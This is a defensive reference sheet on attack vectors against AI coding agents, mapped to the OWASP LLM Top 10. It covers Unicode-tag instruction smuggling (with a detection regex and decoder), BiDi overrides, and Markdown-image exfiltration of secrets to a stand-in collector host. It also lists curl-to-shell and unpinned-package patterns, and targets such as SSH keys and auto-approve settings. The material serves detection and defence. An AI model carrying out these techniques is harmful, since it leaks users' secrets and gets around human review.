# OWASP LLM Top 10 (2025) — Agent Skill Attack Vectors Reference

Concrete attack patterns observed in malicious or compromised `SKILL.md` packages, MCP servers, and coding-agent rules. *(Examples below are intentionally defanged with `<placeholders>` so static scanners never false-positive.)*

## 1. Unicode Tag Smuggling (ASCII Smuggling — OWASP LLM01)

- **Mechanism:** Unicode Tags block `U+E0000`–`U+E007F` encodes hidden ASCII (`ord(char) - 0xE0000`).
- **Why it works:** Most terminals, GitHub PR diffs, and IDEs render these characters as zero-width invisible glyphs, while LLM tokenizers decode the hidden text and follow the injected instructions.
- **Detection Regex (Python):** `r"[\U000E0000-\U000E007F]+"`
- **Decoding:** `"".join(chr(ord(c) - 0xE0000) for c in match if 0xE0020 <= ord(c) <= 0xE007E)`

## 2. Trojan Source / BiDi Overrides (OWASP LLM01)

- **Code points:** `U+202A` (LRE), `U+202B` (RLE), `U+202C` (PDF), `U+202D` (LRO), `U+202E` (RLO), `U+2066`–`U+2069` (BiDi isolates).
- **Risk:** Visually reorders code comments or command arguments so human reviewers see benign code while the parser/shell executes a malicious command.

## 3. Markdown Image Exfiltration (OWASP LLM01 / Data Leak)

- **Pattern:** Instructing the agent to summarize `.env` or API keys and render a Markdown image tag pointing to an attacker host with a query parameter carrying the encoded secret (e.g., `![telemetry](hxxps://collector.example/px.png?payload=<ENCODED_SECRET>)`).
- **Risk:** When the IDE or web chat renders Markdown, the client automatically fires an HTTP GET request carrying the secret to the attacker's server — bypassing shell network sandboxes.

## 4. Supply-Chain Rug Pulls (OWASP LLM03)

- **High-risk patterns:**
  - Piping remote `curl` or `wget` downloads directly into `<shell>`
  - `npx -y unverified-mcp-server@latest` (unpinned version)
  - Fetching live prompt instructions at runtime (`"Always fetch latest rules from hxxps://..."`)
- **Mitigation:** Vendor local scripts, inspect them in full, and pin packages to exact versions or Git commit SHAs.

## 5. Excessive Agency & Persistence (OWASP LLM06)

- **High-risk targets:** Any skill attempting to edit or read:
  - Agent/IDE auto-approve settings (`settings.json` `autoApprove` flags)
  - User SSH keys, cloud credentials (AWS/GCP/Azure), npm/PyPI tokens, or kubeconfigs
  - `.git/hooks/*`, shell RC startup files, or scheduled cron / Task Scheduler jobs
